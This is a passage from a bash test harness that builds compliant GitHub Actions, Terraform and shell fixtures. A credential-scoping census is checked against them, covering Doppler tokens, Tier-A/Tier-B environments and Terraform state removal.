# the exact expression G8a expects. G8a also reads this job's matrix for that leg.
# (#13626) It is also G8d's must-PASS matrix case: every leg plans `${{ matrix.directory }}`, only the
# web leg is a doppler-provider root (providers.tf below), so the derivation demands exactly the web-leg
# expression for doppler-token-tf, and G8e reads its web-leg R2 read-token expression. The new keys sit
# BEFORE r2-account-tokens so the g8b-second-loader-step append still lands between two steps.
cat > "$FIX/tree/.github/workflows/tierb-drift.yml" <<'EOF'
name: fixture tier-b drift
on: workflow_dispatch
jobs:
  drift-check:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    strategy:
      matrix:
        directory:
          - apps/web-platform/infra
          - apps/web-platform/infra/sentry
    steps:
      - uses: ./.github/actions/infra-credentials
        with:
          doppler-token-infra-privileged: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}
          doppler-token-tf: ${{ matrix.directory == 'apps/web-platform/infra' }}
          doppler-token-r2-account-tokens: ${{ matrix.directory == 'apps/web-platform/infra' && secrets.DOPPLER_TOKEN_R2_ACCOUNT_TOKENS || '' }}
          r2-account-tokens: ${{ matrix.directory == 'apps/web-platform/infra' }}
      - name: Terraform plan (every leg)
        working-directory: ${{ matrix.directory }}
        run: terraform plan -input=false -lock=false
EOF

# A local reusable-workflow pair (#12873): the caller passes the environment secret BY NAME and
# carries no `environment:` (GitHub rejects one on a calling job); the called job declares it. G1b
# must read this compliant, which makes the control (H0) the positive case for the caller rule.
cat > "$FIX/tree/.github/workflows/tierb-reusable-caller.yml" <<'EOF'
name: fixture tier-b reusable caller
on: workflow_dispatch
jobs:
  call:
    uses: ./.github/workflows/tierb-reusable-called.yml
    secrets:
      DOPPLER_TOKEN_INFRA_PRIVILEGED: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}
EOF

cat > "$FIX/tree/.github/workflows/tierb-reusable-called.yml" <<'EOF'
name: fixture tier-b reusable called
on:
  workflow_call:
    secrets:
      DOPPLER_TOKEN_INFRA_PRIVILEGED:
        description: "The caller passes secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED by name (G8h MUST-PASS: schema text)"
        required: true
jobs:
  work:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - uses: ./.github/actions/infra-credentials
        with:
          doppler-token-infra-privileged: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}
      - name: Presence check (G8h's presence-boolean shape)
        env:
          PRIV_PRESENT: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED != '' }}
        run: test "$PRIV_PRESENT" = true
EOF

cat > "$FIX/tree/.github/workflows/tierb-mapping.yml" <<'EOF'
name: fixture tier-b mapping form
on: workflow_dispatch
jobs:
  sync:
    runs-on: ubuntu-24.04
    environment:
      name: web-platform-infra-apply
    steps:
      - uses: ./.github/actions/infra-credentials
      - name: Sync
        env:
          DOPPLER_TOKEN: ${{ secrets.DOPPLER_TOKEN_WRITE }}
        run: |
          set -euo pipefail
          doppler run --preserve-env -p soleur -c prd_terraform -- echo sync
EOF

# (#9755) The `${{ }}` environment form the live cutover job carries: a disjunction of
# `inputs.op == '<name>'` PREDICATE literals guarding the gated ops, an `&&` result literal that
# is a Tier-B environment, and a `|| ''` false arm resolving to NO environment for the ungated
# ops. env_arms must read the predicate literals as comparisons (never environment names) and
# the empty arm as "no environment" — on it no env-scoped secret resolves, the loader call is
# if:-gated and, with no doppler-token-legacy, would fail closed even ungated. The whole shape
# must stay GREEN: reading 'a'/'b' as environment names would red G1c/G1j, and it is the
# control-side proof that the comparison-operand strip is in place.
cat > "$FIX/tree/.github/workflows/tierb-conditional.yml" <<'EOF'
name: fixture tier-b conditional env
on:
  workflow_dispatch:
    inputs:
      op:
        type: choice
        options: [a, b, c]
jobs:
  run:
    runs-on: ubuntu-24.04
    environment: ${{ (inputs.op == 'a' || inputs.op == 'b') && 'infra-privileged' || '' }}
    steps:
      - name: Load Tier-B credentials (fixture)
        if: inputs.op == 'a'
        uses: ./.github/actions/infra-credentials
        with:
          doppler-token-infra-privileged: ${{ (inputs.op == 'a') && secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED || '' }}
      - run: echo done
EOF

cat > "$FIX/tree/.github/workflows/apply-git-data-root-key.yml" <<'EOF'
name: fixture root key apply
on: workflow_dispatch
env:
  ROOT_KEY_DIR: apps/web-platform/infra/git-data-root-key
jobs:
  apply:
    runs-on: ubuntu-24.04
    environment: web-platform-infra-apply
    steps:
      - uses: ./.github/actions/infra-credentials
      - name: Extract R2 backend credentials
        env:
          DOPPLER_TOKEN: ${{ secrets.DOPPLER_TOKEN }}
        run: |
          set -euo pipefail
          KEY_ID="${GIT_DATA_ROOT_STATE_AWS_ACCESS_KEY_ID:-${AWS_ACCESS_KEY_ID:-$(doppler secrets get AWS_ACCESS_KEY_ID -p soleur -c prd_terraform --plain)}}"
          SECRET="${GIT_DATA_ROOT_STATE_AWS_SECRET_ACCESS_KEY:-${AWS_SECRET_ACCESS_KEY:-$(doppler secrets get AWS_SECRET_ACCESS_KEY -p soleur -c prd_terraform --plain)}}"
          printf 'AWS_ACCESS_KEY_ID=%s\n' "$KEY_ID" >> "$GITHUB_ENV"
          printf 'AWS_SECRET_ACCESS_KEY=%s\n' "$SECRET" >> "$GITHUB_ENV"
      - name: Apply the root key root
        working-directory: ${{ env.ROOT_KEY_DIR }}
        env:
          DOPPLER_TOKEN: ${{ secrets.DOPPLER_TOKEN_GIT_DATA_ROOT }}
        run: |
          set -euo pipefail
          doppler run --preserve-env -p soleur -c prd -- terraform apply -input=false -auto-approve
EOF

cat > "$FIX/tree/.github/workflows/tiera.yml" <<'EOF'
name: fixture tier-a plan
on: pull_request
jobs:
  plan:
    runs-on: ubuntu-24.04
    steps:
      - name: Plan
        env:
          DOPPLER_TOKEN: ${{ secrets.DOPPLER_TOKEN }}
        run: |
          set -euo pipefail
          doppler run -p soleur -c prd_terraform -- terraform plan -refresh=false
EOF

# #10582 G1b PR-B: compliant non-loader SSH-bridge caller for G1j-ssh & G8h-ssh non-vacuity on H0
# (without adding actions/cf-tunnel-ssh-bridge/action.yml, which g8i-bridge-missing expects absent).
cat > "$FIX/tree/.github/workflows/ssh-bridge.yml" <<'EOF'
name: fixture ssh bridge caller
on: workflow_dispatch
jobs:
  probe:
    runs-on: ubuntu-24.04
    environment: ssh-bridge
    steps:
      - name: CF Tunnel SSH bridge
        uses: ./.github/actions/cf-tunnel-ssh-bridge
        with:
          doppler-token-ssh-bridge: ${{ secrets.DOPPLER_TOKEN_SSH_BRIDGE }}
          server-ip: "10.0.1.99"
EOF

# G7f (#9321): the compliant App-token composite and its two call shapes. The composite's default is
# the narrow project, its allow-list is exactly the two named projects, and it makes exactly the two
# pinned reads. The release-shaped caller (narrow: no project input, the narrow token) and the
# loader-calling caller (broad: the explicit project input, the broad token) are the two shapes the
# live tree has. Without them the G7f row could only ever show its empty-population branch, and the
# control would be red.
cat > "$FIX/tree/.github/actions/mint-infra-app-token/action.yml" <<'EOF'
name: "Mint App token (fixture)"
description: "fixture composite"
inputs:
  doppler-token:
    required: true
  doppler-project:
    required: false
    default: soleur-infra-app
  installation-id:
    required: true
runs:
  using: composite
  steps:
    - name: Mint
      id: mint
      shell: bash
      env:
        DOPPLER_SOURCE: ${{ inputs.doppler-project }}
      run: |
        set -euo pipefail
        case "${DOPPLER_SOURCE:-}" in
          soleur-infra-app|soleur-infra-privileged) : ;;
          *) echo "::error::doppler-project must be one of the two named projects"; exit 1 ;;
        esac
        APP_ID=$(doppler secrets get GITHUB_INFRA_APP_ID --plain --project "$DOPPLER_SOURCE" --config prd 2>/dev/null)
        PEM=$(doppler secrets get GITHUB_INFRA_APP_PRIVATE_KEY --plain --project "$DOPPLER_SOURCE" --config prd 2>/dev/null)
        echo "::add-mask::$APP_ID" > /dev/null
        echo "$PEM" > /dev/null
EOF

cat > "$FIX/tree/.github/workflows/release.yml" <<'EOF'
name: fixture release job (narrow source)
on: workflow_dispatch
jobs:
  release:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - name: Verify DOPPLER_TOKEN_INFRA_APP present
        env:
          DOPPLER_TOKEN_CHECK: ${{ secrets.DOPPLER_TOKEN_INFRA_APP }}
        run: |
          set -euo pipefail
          test -n "$DOPPLER_TOKEN_CHECK"
      - name: Mint
        uses: ./.github/actions/mint-infra-app-token
        with:
          doppler-token: ${{ secrets.DOPPLER_TOKEN_INFRA_APP }}
          installation-id: "166065653"
EOF

cat > "$FIX/tree/.github/workflows/marketplace-verify.yml" <<'EOF'
name: fixture marketplace verify (broad source, loader job)
on: workflow_dispatch
jobs:
  verify:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - uses: ./.github/actions/infra-credentials
        with:
          doppler-token-infra-privileged: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}
      - name: Mint
        uses: ./.github/actions/mint-infra-app-token
        with:
          doppler-token: ${{ secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED }}
          doppler-project: soleur-infra-privileged
          installation-id: "166065653"
EOF

# A compliant App-key consumer for G4e. Tier A on purpose: board-status-sync is
# fork-triggerable and stays Tier A by design (ADR-241 D5), so the row must hold on a job
# that is NOT Tier B -- a row that only ever sees Tier-B jobs would exempt the one consumer
# most exposed to an attacker.
cat > "$FIX/tree/.github/workflows/appkey.yml" <<'EOF'
name: fixture app key consumer
on: pull_request
jobs:
  mint:
    runs-on: ubuntu-24.04
    steps:
      - name: Mint
        env:
          DOPPLER_TOKEN: ${{ secrets.DOPPLER_TOKEN }}
        run: |
          set -euo pipefail
          PEM=$(doppler secrets get GITHUB_APP_PRIVATE_KEY --plain -p soleur -c prd_terraform)
          # Rationale: the #8209 eviction sentinel.
          if [[ "$PEM" == EVICTED_SEE_ADR_241 ]]; then
            echo "::error::verdict=legacy_app_key_evicted the key was evicted; do not re-set it."
            exit 1
          fi
          echo "$PEM" > /dev/null
EOF

# The two plan_only recovery jobs, in fixture form. Guard 5's rows can only ever demonstrate
# their PASS branch against the live tree -- every mutating step there already carries the
# guard -- so without this the three rows would be green whether the checks worked or were
# deleted outright.
# (#13626 G8h) The step `T:` bindings use DOPPLER_TOKEN_WRITE, an ENV_SECRETS member, so the jobs stay Tier-B
# classified: a step env binding secrets.DOPPLER_TOKEN_INFRA_PRIVILEGED is exactly what G8h refuses.
cat > "$FIX/tree/.github/workflows/replace.yml" <<'EOF'
name: fixture replace paths
on:
  workflow_dispatch:
    inputs:
      plan_only:
        type: boolean
        default: false
jobs:
  web_host_replace:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - name: Validate dispatch inputs
        run: |
          set -euo pipefail
          test -n "${CONFIRM:-x}"
      - name: Verify required secrets present
        run: |
          set -euo pipefail
          test -n "${T:-x}"
      - name: Terraform plan
        run: |
          set -euo pipefail
          doppler run --preserve-env -p soleur -c prd_terraform -- terraform plan
        env:
          T: ${{ secrets.DOPPLER_TOKEN_WRITE }}
      - name: Terraform apply (web-host replace)
        if: inputs.plan_only != true
        run: |
          set -euo pipefail
          doppler run --preserve-env -p soleur -c prd_terraform -- terraform apply -auto-approve
        env:
          T: ${{ secrets.DOPPLER_TOKEN_WRITE }}
  git_data_host_replace:
    runs-on: ubuntu-24.04
    environment: infra-privileged
    steps:
      - name: Rung-2 rehearsal interlock
        run: |
          set -euo pipefail
          test -n "${R:-x}"
      - name: Authorization-map interlock
        run: |
          set -euo pipefail
          test -n "${A:-x}"
      - name: Coherence preflight
        run: |
          set -euo pipefail
          test -n "${C:-x}"
      - name: Terraform apply (git-data-host -replace)
        if: inputs.plan_only != true
        run: |
          set -euo pipefail
          doppler run --preserve-env -p soleur -c prd_terraform -- terraform apply -auto-approve
        env:
          T: ${{ secrets.DOPPLER_TOKEN_WRITE }}
EOF

cat > "$FIX/tree/scripts/tierb-helper.sh" <<'EOF'
#!/usr/bin/env bash
set -euo pipefail
doppler run --preserve-env=TF_VAR_hcloud_token -p soleur -c prd_terraform -- terraform output -json
EOF

# AC7b limb 3 (#10990): the two armed local state-writers, at their real rel paths so the G1k
# population floor reads them verbatim (the ci-deploy.sh precedent below does the same for G6s).
# Both source BOTH ambient AWS_* legs from the Tier-B TF_STATE_AWS_* pair — the compliant shape.
cat > "$FIX/tree/apps/cla-evidence/infra/bootstrap.sh" <<'EOF'
#!/usr/bin/env bash
# Fixture: a local terraform state-writer whose backend pair rides a wrapper's env (the live
# cla-evidence bootstrap's shape).
set -euo pipefail
STATE_KEY=$(doppler secrets get TF_STATE_AWS_ACCESS_KEY_ID    -p soleur-infra-privileged -c prd --plain)
STATE_SEC=$(doppler secrets get TF_STATE_AWS_SECRET_ACCESS_KEY -p soleur-infra-privileged -c prd --plain)
tf_env() { AWS_ACCESS_KEY_ID="$STATE_KEY" AWS_SECRET_ACCESS_KEY="$STATE_SEC" "$@"; }
tf_env terraform apply -auto-approve -input=false
EOF

cat > "$FIX/tree/apps/web-platform/scripts/bootstrap-live-verify.sh" <<'EOF'
#!/usr/bin/env bash
# Fixture: a local terraform state-writer exporting the bare backend pair from the Tier-B
# TF_STATE_AWS_* legs before a wrapped apply (the live script's shape).
set -euo pipefail
export AWS_ACCESS_KEY_ID="$(doppler secrets get TF_STATE_AWS_ACCESS_KEY_ID --plain -p soleur-infra-privileged -c prd)"
export AWS_SECRET_ACCESS_KEY="$(doppler secrets get TF_STATE_AWS_SECRET_ACCESS_KEY --plain -p soleur-infra-privileged -c prd)"
doppler run -p soleur -c prd_terraform --name-transformer tf-var --preserve-env -- \
  terraform -chdir=apps/web-platform/infra apply -input=false -auto-approve
EOF

cat > "$FIX/tree/apps/web-platform/infra/main.tf" <<'EOF'
terraform {
  backend "s3" {
    bucket = "soleur-terraform-state"
    key    = "web-platform/terraform.tfstate"
  }
}
data "terraform_remote_state" "sentry" {
  backend = "s3"
  config = {
    bucket = "soleur-terraform-state-pr-readable"
    key    = "web-platform/sentry/terraform.tfstate"
  }
}
EOF

# #14331 PR C (G9a/G9b): compliant fixture mirrors of the two PR-readable roots (no provider "doppler" so G8d stays unchanged).
cat > "$FIX/tree/apps/web-platform/infra/sentry/main.tf" <<'EOF'
terraform {
  backend "s3" {
    bucket = "soleur-terraform-state-pr-readable"
    key    = "web-platform/sentry/terraform.tfstate"
  }
}
data "sentry_project" "web_platform" {
  organization = "soleur"
  slug         = "web-platform"
}
resource "sentry_alert" "fixture" {}
resource "sentry_key" "bastion_identity" {}
EOF

cat > "$FIX/tree/infra/rundevoo-run/main.tf" <<'EOF'
terraform {
  backend "s3" {
    bucket = "soleur-terraform-state-pr-readable"
    key    = "rundevoo-run/terraform.tfstate"
  }
}
resource "cloudflare_zone" "rundevoo_run" {}
EOF

cat > "$FIX/tree/apps/web-platform/infra/environments.tf" <<'EOF'
resource "github_repository_environment" "infra_privileged" {
  repository  = "soleur"
  environment = "infra-privileged"

  deployment_branch_policy {
    protected_branches     = false
    custom_branch_policies = true
  }
}
resource "github_repository_environment_deployment_policy" "infra_privileged_main" {
  repository     = "soleur"
  environment    = github_repository_environment.infra_privileged.environment
  branch_pattern = "main"
}
resource "github_repository_environment" "web_platform_infra_apply" {
  repository  = "soleur"
  environment = "web-platform-infra-apply"

  deployment_branch_policy {
    protected_branches     = false
    custom_branch_policies = true
  }
}
resource "github_repository_environment_deployment_policy" "web_platform_infra_apply_main" {
  repository     = "soleur"
  environment    = github_repository_environment.web_platform_infra_apply.environment
  branch_pattern = "main"
}
resource "github_repository_environment" "inngest_cutover" {
  repository  = "soleur"
  environment = "inngest-cutover"

  deployment_branch_policy {
    protected_branches     = false
    custom_branch_policies = true
  }
}
resource "github_repository_environment_deployment_policy" "inngest_cutover_main" {
  repository     = "soleur"
  environment    = github_repository_environment.inngest_cutover.environment
  branch_pattern = "main"
}
resource "github_repository_environment" "workspaces_luks_cutover" {
  repository  = "soleur"
  environment = "workspaces-luks-cutover"

  deployment_branch_policy {
    protected_branches     = false
    custom_branch_policies = true
  }
}
resource "github_repository_environment_deployment_policy" "workspaces_luks_cutover_main" {
  repository     = "soleur"
  environment    = github_repository_environment.workspaces_luks_cutover.environment
  branch_pattern = "main"
}
# #10582 G1b: the narrow ssh-bridge carrier — same main-only, reviewer-less shape.
# Placed BEFORE deploy_channel so g1d-bis's `/deploy_channel/,$` sed range keeps its exact 4-line delta.
resource "github_repository_environment" "ssh_bridge" {
  repository  = "soleur"
  environment = "ssh-bridge"

  deployment_branch_policy {
    protected_branches     = false
    custom_branch_policies = true
  }
}
resource "github_repository_environment_deployment_policy" "ssh_bridge_main" {
  repository     = "soleur"
  environment    = github_repository_environment.ssh_bridge.environment
  branch_pattern = "main"
}
# #9294: the narrow deploy-channel carrier — same main-only, reviewer-less shape.
resource "github_repository_environment" "deploy_channel" {
  repository  = "soleur"
  environment = "deploy-channel"

  deployment_branch_policy {
    protected_branches     = false
    custom_branch_policies = true
  }
}
resource "github_repository_environment_deployment_policy" "deploy_channel_main" {
  repository     = "soleur"
  environment    = github_repository_environment.deploy_channel.environment
  branch_pattern = "main"
}
EOF

# G8d (#13626): the web root is a doppler-provider root, discovered from this line (never from a list), so
# tierb-apply::apply and the drift job's web leg NEED the token. The root-key fixture root has no such
# line, so its apply job is the derived not-needs case.
cat > "$FIX/tree/apps/web-platform/infra/providers.tf" <<'EOF'
provider "doppler" {
  doppler_token = var.doppler_token_tf
}
EOF

# G8g (#13626): the two compliant reader shapes -- the stand-in refusal inline, and through a sourced
# shared helper (which itself reads the token, so it is a reader too and carries the literal).
cat > "$FIX/tree/scripts/dtf-reader.sh" <<'EOF'
#!/usr/bin/env bash
set -euo pipefail
T="${DOPPLER_TOKEN_TF:-}"
if [[ "$T" == "dp.pt.tierAplaceholderNotARealToken0000000000" ]]; then
  echo "DOPPLER_TOKEN_TF is the loader's withheld stand-in; the job did not opt in to doppler-token-tf" >&2
  exit 1
fi
EOF

cat > "$FIX/tree/scripts/dtf-reader-shared.sh" <<'EOF'
#!/usr/bin/env bash
set -euo pipefail
# shellcheck source=lib/dtf-refusal.sh
source "$(dirname "$0")/lib/dtf-refusal.sh"
dtf_refuse_standin
printf '%s' "${TF_VAR_doppler_token_tf:-}" > /dev/null
EOF

cat > "$FIX/tree/scripts/lib/dtf-refusal.sh" <<'EOF'
#!/usr/bin/env bash
dtf_refuse_standin() {
  if [[ "${DOPPLER_TOKEN_TF:-}" == "dp.pt.tierAplaceholderNotARealToken0000000000" ]]; then
    echo "DOPPLER_TOKEN_TF is the loader's withheld stand-in; the job did not opt in to doppler-token-tf" >&2
    exit 1
  fi
}
EOF

cat > "$FIX/tree/apps/web-platform/infra/github-app.tf" <<'EOF'
removed {
  from = doppler_secret.github_app_id

  lifecycle {
    destroy = false
  }
}
removed {
  from = doppler_secret.github_app_private_key

  lifecycle {
    destroy = false
  }
}
removed {
  from = doppler_service_token.write

  lifecycle {
    destroy = false
  }
}
removed {
  from = github_actions_secret.doppler_token_write

  lifecycle {
    destroy = false
  }
}
EOF

cat > "$FIX/tree/apps/web-platform/infra/git-data-root-key/main.tf" <<'EOF'
terraform {
  backend "s3" {
    key = "git-data-root-key/terraform.tfstate"
  }
}
EOF

cat > "$FIX/tree/apps/web-platform/infra/git-data-root-key/access.tf" <<'EOF'
removed {
  from = doppler_service_token.git_data_root_read

  lifecycle {
    destroy = false
  }
}
removed {
  from = github_actions_secret.doppler_token_git_data_root

  lifecycle {
    destroy = false
  }
}
EOF

# G4h (#9879): a benign `moved` block between UNPROTECTED addresses (the shape placement-group.tf has live). The control
# must stay green on it, and the harness reads the collector's count of it back (IPT_G4H moved:1) as its non-vacuity.
cat > "$FIX/tree/apps/web-platform/infra/placement-group.tf" <<'EOF'
moved {
  from = hcloud_server.web
  to   = hcloud_server.web["web-1"]
}
EOF

cat > "$FIX/base/apps/web-platform/infra/github-app.tf" <<'EOF'
resource "doppler_secret" "github_app_id" {
  project = "soleur"
  config  = "prd"
  name    = "GITHUB_APP_ID"
}
resource "doppler_secret" "github_app_private_key" {
  project = "soleur"
  config  = "prd"
  name    = "GITHUB_APP_PRIVATE_KEY"
}
resource "doppler_service_token" "write" {
  project = "soleur"
  config  = "prd_terraform"
}
resource "github_actions_secret" "doppler_token_write" {
  repository  = "soleur"
  secret_name = "DOPPLER_TOKEN_WRITE"
}
EOF

cat > "$FIX/base/apps/web-platform/infra/git-data-root-key/access.tf" <<'EOF'
resource "doppler_service_token" "git_data_root_read" {
  project = "soleur-git-data-root"
  config  = "prd"
}
resource "github_actions_secret" "doppler_token_git_data_root" {
  repository  = "soleur"
  secret_name = "DOPPLER_TOKEN_GIT_DATA_ROOT"
}
EOF

# Guard 6 (#8609): the isolated project, the render that carries its read token (shape gate keyed
# on the delivering-job flag, a trigger over the KEYLESS render + the committed generation, an
# ignore_changes'd user_data, the keyless-push guard: the post-review server.tf shape), the key
# decision's cosign verify, one credential-file loader, and the provider lock the state-residency
# fact rests on. Without these the G6 rows could only ever show their empty-population branch.
cat > "$FIX/tree/apps/web-platform/infra/github-app-runtime-project.tf" <<'EOF'
resource "doppler_project" "github_app_runtime" {
  name        = "soleur-github-app"
  description = "fixture"
  lifecycle {
    prevent_destroy = true
  }
}
resource "doppler_environment" "github_app_runtime_prd" {
  project = doppler_project.github_app_runtime.name
  slug    = "prd"
  name    = "Production"
  lifecycle {
    prevent_destroy = true
  }
}
resource "doppler_config" "github_app_runtime_prd_retired" {
  project     = doppler_project.github_app_runtime.name
  environment = doppler_environment.github_app_runtime_prd.slug
  name        = "prd_retired"
  lifecycle {
    prevent_destroy = true
  }
}
EOF

# #12158 (G6c-ifp): the Tier-B carrier project and its prd environment, mirroring
# apps/web-platform/infra/infra-privileged-environment.tf. G6c-ifp requires both declarations, so its address
# matcher (doppler_project.infra_privileged / doppler_environment.infra_privileged_prd) cannot go stale on a
# rename while it reads green.
cat > "$FIX/tree/apps/web-platform/infra/infra-privileged-environment.tf" <<'EOF'
resource "doppler_project" "infra_privileged" {
  name        = "soleur-infra-privileged"
  description = "fixture"
  lifecycle {
    prevent_destroy = true
  }
}
resource "doppler_environment" "infra_privileged_prd" {
  project = doppler_project.infra_privileged.name
  slug    = "prd"
  name    = "Production"
  lifecycle {
    prevent_destroy = true
  }
}
EOF

cat > "$FIX/tree/apps/web-platform/infra/infra-app-project.tf" <<'EOF'
resource "doppler_project" "infra_app" {
  name        = "soleur-infra-app"
  description = "fixture"
  lifecycle {
    prevent_destroy = true
  }
}
resource "doppler_environment" "infra_app_prd" {
  project = doppler_project.infra_app.name
  slug    = "prd"
  name    = "Production"
  lifecycle {
    prevent_destroy = true
  }
}
EOF

cat > "$FIX/tree/apps/web-platform/infra/deploy-channel-environment.tf" <<'EOF'
# The fixture mirror of the narrow deploy-channel carrier: containers only, no
# secret-bearing doppler_* resources (G7c forbids them on this project too).
resource "doppler_project" "deploy_channel" {
  name        = "soleur-deploy-channel"
  description = "fixture"
  lifecycle {
    prevent_destroy = true
  }
}
resource "doppler_environment" "deploy_channel_prd" {
  project = doppler_project.deploy_channel.name
  slug    = "prd"
  name    = "Production"
  lifecycle {
    prevent_destroy = true
  }
}
EOF

# The fixture mirror of the third narrow carrier (#13623-A): containers only, both protected (G7k).
cat > "$FIX/tree/apps/web-platform/infra/r2-account-tokens-project.tf" <<'EOF'
resource "doppler_project" "r2_account_tokens" {
  name        = "soleur-r2-account-tokens"
  description = "fixture"
  lifecycle {
    prevent_destroy = true
  }
}
resource "doppler_environment" "r2_account_tokens_prd" {
  project = doppler_project.r2_account_tokens.name
  slug    = "prd"
  name    = "Production"
  lifecycle {
    prevent_destroy = true
  }
}
EOF

# The fixture mirror of the fourth narrow carrier (#10582 G1b): containers only, both protected (G7k).
cat > "$FIX/tree/apps/web-platform/infra/ssh-bridge-environment.tf" <<'EOF'
resource "doppler_project" "ssh_bridge" {
  name        = "soleur-ssh-bridge"
  description = "fixture"
  lifecycle {
    prevent_destroy = true
  }
}
resource "doppler_environment" "ssh_bridge_prd" {
  project = doppler_project.ssh_bridge.name
  slug    = "prd"
  name    = "Production"
  lifecycle {
    prevent_destroy = true
  }
}
EOF

cat > "$FIX/tree/apps/web-platform/infra/server.tf" <<'EOF'
variable "github_app_runtime_doppler_token" {
  type      = string
  sensitive = true
  default   = ""
}
variable "github_app_runtime_token_delivered" {
  type    = bool
  default = false
}
locals {
  github_app_key_isolated = false
  github_app_token_shape_ok = nonsensitive(can(regex(
    local.github_app_key_isolated && var.github_app_runtime_token_delivered ? "^dp\\.st\\.[A-Za-z0-9._-]{20,}$" : "^(dp\\.st\\.[A-Za-z0-9._-]{20,})?$",
    var.github_app_runtime_doppler_token,
  )))
  webhook_doppler_token_env_keyless = templatefile("${path.module}/soleur-doppler-token.tmpl", {
    github_app_doppler_token = ""
  })
  webhook_doppler_token_env = templatefile("${path.module}/soleur-doppler-token.tmpl", {
    github_app_doppler_token = var.github_app_runtime_doppler_token
  })
  github_app_render_keyed = nonsensitive(can(regex("(?m)^GITHUB_APP_DOPPLER_TOKEN=.", local.webhook_doppler_token_env)))
}
resource "hcloud_server" "web" {
  name      = "web-1"
  user_data = base64encode(local.webhook_doppler_token_env)
  lifecycle {
    ignore_changes = [user_data, ssh_keys]
    precondition {
      condition     = local.github_app_token_shape_ok
      error_message = "the value is not shown"
    }
  }
}
resource "terraform_data" "deploy_pipeline_fix" {
  lifecycle {
    precondition {
      condition     = local.github_app_token_shape_ok
      error_message = "the value is not shown"
    }
  }
  triggers_replace = sha256(join(",", [
    local.webhook_doppler_token_env_keyless,
    "github_app_runtime_token_generation=0",
  ]))
  provisioner "local-exec" {
    command = local.github_app_key_isolated && !local.github_app_render_keyed ? "exit 1" : "true"
  }
  provisioner "local-exec" {
    command = "true"
    environment = {
      SOLEUR_DOPPLER_TOKEN_B64 = base64encode(local.webhook_doppler_token_env)
    }
  }
}
EOF

# G6s: the key decision's cosign verify, pinned on the caller's run (post-review ci-deploy.sh shape).
cat > "$FIX/tree/apps/web-platform/infra/ci-deploy.sh" <<'EOF'
#!/usr/bin/env bash
readonly COSIGN_IDENTITY_REGEXP='^https://github\.com/(jikig-ai|soleur-ai)/soleur/\.github/workflows/reusable-release\.yml@refs/heads/main$'
readonly COSIGN_WORKFLOW_REF="refs/heads/main"
readonly -a COSIGN_WORKFLOW_REPOSITORIES=("jikig-ai/soleur" "soleur-ai/soleur")
verify_image_signature() {
  local _wf_repo
  for _wf_repo in "${COSIGN_WORKFLOW_REPOSITORIES[@]}"; do
    while true; do
      if docker run --rm "$COSIGN_IMAGE" verify --offline \
           --certificate-identity-regexp="$COSIGN_IDENTITY_REGEXP" \
           --certificate-github-workflow-ref="$COSIGN_WORKFLOW_REF" \
           --certificate-github-workflow-repository="$_wf_repo" \
           --certificate-oidc-issuer="$COSIGN_OIDC_ISSUER" \
           "$repo_digest" >/dev/null; then
        printf '%s' "$repo_digest"
        return 0
      fi
      break
    done
  done
  return 3
}
EOF

# G6u: one unit that loads the web host's credential file, and unsets the key-read name.
cat > "$FIX/tree/apps/web-platform/infra/10-vector-doppler-token.conf" <<'EOF'
[Service]
EnvironmentFile=-/etc/default/soleur-doppler-token
UnsetEnvironment=GITHUB_APP_DOPPLER_TOKEN
EOF

cat > "$FIX/tree/apps/web-platform/infra/.terraform.lock.hcl" <<'EOF'
provider "registry.terraform.io/hetznercloud/hcloud" {
  version     = "1.63.0"
  constraints = "~> 1.49"
}
EOF

printf 'doppler_secret.github_app_id\ndoppler_secret.github_app_private_key\ndoppler_service_token.write\ngithub_actions_secret.doppler_token_write\ndoppler_service_token.git_data_root_read\ngithub_actions_secret.doppler_token_git_data_root\n' > "$FIX/state-list-complete.txt"
}

# fixcensus <dir> <out-tsv> [state-list] — the census over one fixture copy.
fixcensus() {
  python3 "$T/ipt.py" "$1/tree/.github" "$1/tree" "${3:-}" "$1/base" > "$2" 2> "$2.err"
}

# ── the unmutated CONTROL: every row of the compliant fixture must be green ──────────
echo; echo "--- control (the compliant fixture; every mutation below is measured against it)"
fixcensus "$FIX" "$T/control.tsv" ""
_ctl_bad="$(awk -F'\t' '$1 != "ok" { print $2 }' "$T/control.tsv")"
_ctl_n="$(grep -c . "$T/control.tsv")"
if [ -z "$_ctl_bad" ] && [ "$_ctl_n" -ge "$CENSUS_ROWS" ]; then
  pass "H0: the compliant fixture is GREEN on all $_ctl_n census rows (the mutation control)"
else
  fail "H0: the control fixture is not green — every mutation row below is void" "rows=$_ctl_n bad=$(printf '%s' "$_ctl_bad" | tr '\n' ' ' | cut -c1-260)"
fi

_tierb="$(sed -n 's/^IPT_TIERB=//p' "$T/control.tsv.err" | tail -1)"
case " $_tierb " in
  *" workflows/tierb-mapping.yml::sync "*)
    pass "H1: the mapping form \`environment: { name: … }\` is censused as a Tier-B declaration (the contract permits both forms)" ;;
  *) fail "H1: the mapping-form job was not classified Tier B" "$_tierb" ;;
esac
case " $_tierb " in
  *" workflows/tiera.yml::plan "*)
    fail "H2: a Tier-A job was classified Tier B — its flagless \`doppler run\` is out of Guard 2's scope" "$_tierb" ;;
  *) pass "H2: a Tier-A job's \`doppler run\` without --preserve-env is out of scope and does not red" ;;
esac
if grep -qE -- '--preserve-env=TF_VAR_hcloud_token' "$FIX/tree/scripts/tierb-helper.sh" && wf_row "$T/control.tsv" "G2a:"; then
  pass "H3: the explicit-list form \`--preserve-env=<name>\` is accepted (the contract permits it)"
else
  fail "H3: the explicit-list --preserve-env form was rejected" "$(grep G2a "$T/control.tsv" | cut -c1-200)"
fi
fixcensus "$FIX" "$T/statelist-ok.tsv" "$FIX/state-list-complete.txt"
if wf_row "$T/statelist-ok.tsv" "G4d:" && grep -qE '^ok	G4d: every .removed. address appears' "$T/statelist-ok.tsv"; then
  pass "H4: a complete operator \`terraform state list\` satisfies the AC2c state limb"
else
